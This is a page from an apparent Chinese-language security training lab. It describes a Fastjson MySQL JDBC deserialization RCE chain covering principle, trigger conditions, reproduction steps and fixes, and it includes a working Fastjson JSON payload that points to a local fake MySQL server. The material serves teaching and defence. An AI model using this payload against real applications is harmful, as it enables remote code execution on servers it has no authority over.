---
id: mysql-jdbc
title: MySQL JDBC 反序列化 RCE
category: RCE链
navLabel: MySQL JDBC RCE
navOrder: 22
learnOrder: 36
difficulty: 高级
affected: "Fastjson 1.2.47~1.2.83（需 mysql 5.1.x）"
dependencies: mysql-connector-java 5.1.11~5.1.48
scenario: mysql-jdbc
businessEndpoint: /app/api/order/query
businessField: orderParams
summary: 通过 JDBC4Connection 的 statementInterceptors=ServerStatusDiffInterceptor 与 autoDeserialize=true，让 MySQL 服务端返回恶意序列化对象导致 RCE。
versions: 1.2.47~1.2.83
---

# MySQL JDBC 反序列化 RCE

## 概览
通过 JDBC4Connection 的 statementInterceptors=ServerStatusDiffInterceptor 与 autoDeserialize=true，让 MySQL 服务端返回恶意序列化对象导致 RCE。

> 适用版本：Fastjson 1.2.47~1.2.83（需 mysql 5.1.x）　依赖：mysql-connector-java 5.1.11~5.1.48

## 原理
- 客户端连接 fake MySQL 服务端
- statementInterceptors 触发读取服务端返回的序列化数据
- autoDeserialize=true 时反序列化任意对象（CC 链）

## 调用链
点击右上「🔗 查看调用链」逐层展开：入口 → 解析/校验 → gadget → sink。

## 触发条件
- 目标 classpath 有 mysql-connector-java 5.1.x
- 可控连接参数
- 存在 fake MySQL 服务端提供恶意数据

## 复现步骤
1. 启动 fake MySQL 服务端并提供 CC 序列化数据
2. 发送 JDBC4Connection payload
3. 验证连接日志与命令执行

## Payload
```json
{"@type":"com.mysql.jdbc.JDBC4Connection","hostToConnectTo":"127.0.0.1","portToConnectTo":3306,"info":{"user":"x","password":"x","statementInterceptors":"com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor","autoDeserialize":"true"},"databaseToConnectTo":"db","url":""}
```

## 检测与修复
- 升级 mysql-connector
- 关闭 autoDeserialize
- 限制 JDBC 连接参数可控

## 业务场景绑定
- 业务端点：`/app/api/order/query`
- 注入字段：`orderParams`
- 在右侧「业务场景 → 个人中心/订单查询」中编辑该字段即可复现。
